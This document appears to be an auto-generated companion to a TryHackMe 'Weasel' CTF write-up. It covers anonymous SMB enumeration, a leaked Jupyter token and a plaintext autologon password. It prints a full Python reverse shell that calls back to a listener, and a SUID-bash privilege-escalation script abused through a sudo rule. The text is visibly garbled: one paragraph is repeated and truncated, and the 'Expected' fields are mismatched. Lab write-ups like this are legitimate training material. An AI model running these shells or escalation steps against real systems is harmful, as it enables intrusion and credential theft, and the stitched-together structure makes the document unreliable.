# Reconnaissance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-096B4FF06EF633F4`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/Weasel/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Weasel/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

We can try to check if smb allows for null or anonymous authentication: Null: cme smb {target_ip} -u '' -p '' This gives us an access denied Anonymous: cme smb {target_ip} -u 'a' -p '' This allows us to log in We can now try doing some enumeration: cme smb {target_ip} -u 'a' -p '' --groups --local-groups --loggedon-users --rid-brute --sessions --users --shares --pass-pol We got some really useful information: We have a list of some users: We can also read IPC$ We can access the share with smbclient -N //{target_ip}/datasci-team In here, we find the jupyter notebooks token in misc/jupyter-token.txt 067470c5ddsadc54153ghfjd817d15b5d5f5341e56b0dsad78a

## Concept

We can try to check if smb allows for null or anonymous authentication: Null: cme smb {target_ip} -u '' -p '' This gives us an access denied Anonymous: cme smb {target_ip} -u 'a' -p '' This allows us to log in We can now try doing some enumeration: cme smb {target_ip} -u 'a' -p '' --groups --local-groups --loggedon-users --rid-brute --sessions --users --shares --pass-pol We got some really useful information: We have a list of some users: We can also read IPC$ We can access the share with smbclient -N //{target_ip}/datasci-team In here, we find the jupyter notebooks token in misc/jupyter-token.txt 067470c5ddsadc54153ghfjd817d15b5d5f5341e56b0dsad78a

## Objective

Reproduce the documented solution for Reconnaissance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- smb
- smb (command 2)
- smb (command 3)
- RCE

## Tools

nmap, netcat, python, file, smbclient

## Phases

### analysis: smb

We can try to check if smb allows for null or anonymous authentication: Null: cme smb {target_ip} -u '' -p '' This gives us an access denied Anonymous: cme smb {target_ip} -u 'a' -p '' This allows us to log in We can now try doing some enumeration: cme smb {target_ip} -u 'a' -p '' --groups --local-groups --loggedon-users --rid-brute --sessions --users --shares --pass-pol We got some really useful information: We have a list of some users: We can also read IPC$ We can access the share with smb

Documented artifact:
SMB         {target_ip}    445    DEV-DATASCI-JUP  [*] Windows 10.0 Build 17763 x64 (name:DEV-DATASCI-JUP) (domain:DEV-DATASCI-JUP) (signing:False) (SMBv1:False)
SMB         {target_ip}    445    DEV-DATASCI-JUP  [+] DEV-DATASCI-JUP\a: 
SMB         {target_ip}    445    DEV-DATASCI-JUP  [+] Enumerated shares
SMB         {target_ip}    445    DEV-DATASCI-JUP  Share           Permissions     Remark
SMB         {target_ip}    445    DEV-DATASCI-JUP  -----           -----------     ------
SMB         {target_ip}    445    DEV-DATASCI-JUP  ADMIN$                          Remote Admin
SMB         {target_ip}    445    DEV-DATASCI-JUP  C$                              Default share
SMB         {target_ip}    445    DEV-DATASCI-JUP  datasci-team    READ,WRITE      
SMB         {target_ip}    445    DEV-DATASCI-JUP  IPC$            READ            Remote IPC
SMB         {target_ip}    445    DEV-DATASCI-JUP  [+] Enumerated sessions
SMB         {target_ip}    445    DEV-DATASC

**Expected:** gives us an access denied Anonymous: cme smb 10.

### analysis: smb (command 2)

We can try to check if smb allows for null or anonymous authentication: Null: cme smb {target_ip} -u '' -p '' This gives us an access denied Anonymous: cme smb {target_ip} -u 'a' -p '' This allows us to log in We can now try doing some enumeration: cme smb {target_ip} -u 'a' -p '' --groups --local-groups --loggedon-users --rid-brute --sessions --users --shares --pass-pol We got some really useful information: We have a list of some users: We can also read IPC$ We can access the share with smb

Documented artifact:
Administrator
Guest
DefaultAccount
WDAGUtilityAccount
None
dev-datasci-lowpriv
sshd

**Expected:** gives us an access denied Anonymous: cme smb 10.

### analysis: smb (command 3)

We can try to check if smb allows for null or anonymous authentication: Null: cme smb {target_ip} -u '' -p '' This gives us an access denied Anonymous: cme smb {target_ip} -u 'a' -p '' This allows us to log in We can now try doing some enumeration: cme smb {target_ip} -u 'a' -p '' --groups --local-groups --loggedon-users --rid-brute --sessions --users --shares --pass-pol We got some really useful information: We have a list of some users: We can also read IPC$ We can access the share with smb

Documented artifact:
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
datasci-team    READ,WRITE      
IPC$            READ            Remote IPC

**Expected:** gives us an access denied Anonymous: cme smb 10.

### exploitation: RCE

This isn't exactly a vulnerability in itself, but we can add a new python3 notebook and get it to execute code for us. I got a revshell from revshells.com We can start our listener with nc -lvnp 1337 and execute the code. This gets us a callback: uname -a There is an ssh private key in /home/dev-datasci/dev-datasci-lowpriv_id_ed25519 Because we know there is a user called dev-datasci-lowpriv, we can log in with ssh -i user.priv dev-datasci-lowpriv@{target_ip} We get the user flag in C:\Users\de

```python
import os,socket,subprocess,threading;
def s2p(s, p):
    while True:
        data = s.recv(1024)
        if len(data) > 0:
            p.stdin.write(data)
            p.stdin.flush()

def p2s(s, p):
    while True:
        s.send(p.stdout.read(1))

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{target_ip}",1337))

p=subprocess.Popen(["sh"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE)

s2p_thread = threading.Thread(target=s2p, args=[s, p])
s2p_thread.daemon = True
s2p_thread.start()

p2s_thread = threading.Thread(target=p2s, args=[s, p])
p2s_thread.daemon = True
p2s_thread.start()

try:
    p.wait()
except KeyboardInterrupt:
    s.close()
```

**Expected:** Linux DEV-DATASCI-JUP 4.4.0-17763-Microsoft #2268-Microsoft Thu Oct 07 16:36:00 PST 2021 x86_64 x86_64 x86_64 GNU/Linux

### exploitation: RCE (command 2)

This isn't exactly a vulnerability in itself, but we can add a new python3 notebook and get it to execute code for us. I got a revshell from revshells.com We can start our listener with nc -lvnp 1337 and execute the code. This gets us a callback: uname -a There is an ssh private key in /home/dev-datasci/dev-datasci-lowpriv_id_ed25519 Because we know there is a user called dev-datasci-lowpriv, we can log in with ssh -i user.priv dev-datasci-lowpriv@{target_ip} We get the user flag in C:\Users\de

Documented artifact:
<REDACTED_PRIVATE_KEY>

**Expected:** Linux DEV-DATASCI-JUP 4.4.0-17763-Microsoft #2268-Microsoft Thu Oct 07 16:36:00 PST 2021 x86_64 x86_64 x86_64 GNU/Linux

### analysis: AlwaysInstallElevated (Method 1)

We can use PowerUp.ps1 to look for privesc vectors First, import with Import-Module .\PowerUp.ps1 Then run Invoke-AllChecks The last result is as follows: Note that the AlwaysInstallElevated registry key is set to true, which means things are automatically installed as admin. PowerUp has an abuse function written for this already, but we can't run it because their msi uses a gui to add a user to the admin group. We do have the password for the machine now, as it was stored in plain text in the r

Documented artifact:
Check         : AlwaysInstallElevated Registry Key
AbuseFunction : Write-UserAddMSI

DefaultDomainName    : DEV-DATASCI-JUP
DefaultUserName      : dev-datasci-lowpriv
DefaultPassword      : wUqnKWqzha*W!PWrPRWi!M8faUn
AltDefaultDomainName : 
AltDefaultUserName   : 
AltDefaultPassword   : 
Check                : Registry Autologons

### analysis: WSL Mounting (Method 2)

On the linux machine, we can run the following: sudo -l /home/dev-datasci/.local/bin/jupyter doesn't exist, so we can make it ourselves We can make the file ourselves and make it give bash suid perms: We can then run sudo ./jupyter -p to get a shell with euid 0. To switch to a pure root account, we can run the following: Notice that there is a file /etc/wsl.conf, which indicates that we are in wsl. We can mount the C drive with mount -t drvfs C: /mnt/c From here, we can access root.txt in C:\Use

Documented artifact:
Matching Defaults entries for dev-datasci on DEV-DATASCI-JUP:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User dev-datasci may run the following commands on DEV-DATASCI-JUP:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: /home/dev-datasci/.local/bin/jupyter, /bin/su dev-datasci
        -c *

### analysis: WSL Mounting (Method 2) (command 2)

On the linux machine, we can run the following: sudo -l /home/dev-datasci/.local/bin/jupyter doesn't exist, so we can make it ourselves We can make the file ourselves and make it give bash suid perms: We can then run sudo ./jupyter -p to get a shell with euid 0. To switch to a pure root account, we can run the following: Notice that there is a file /etc/wsl.conf, which indicates that we are in wsl. We can mount the C drive with mount -t drvfs C: /mnt/c From here, we can access root.txt in C:\Use

```bash
#!/bin/bash
chmod +s /bin/bash
```

### analysis: WSL Mounting (Method 2) (command 3)

On the linux machine, we can run the following: sudo -l /home/dev-datasci/.local/bin/jupyter doesn't exist, so we can make it ourselves We can make the file ourselves and make it give bash suid perms: We can then run sudo ./jupyter -p to get a shell with euid 0. To switch to a pure root account, we can run the following: Notice that there is a file /etc/wsl.conf, which indicates that we are in wsl. We can mount the C drive with mount -t drvfs C: /mnt/c From here, we can access root.txt in C:\Use

```bash
perl -MEnglish -e '$UID = 0; $<REDACTED_FLAG> = "/bin:/usr/bin:/sbin:/usr/sbin"; exec "su - root"'
```

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/Weasel/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Weasel/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
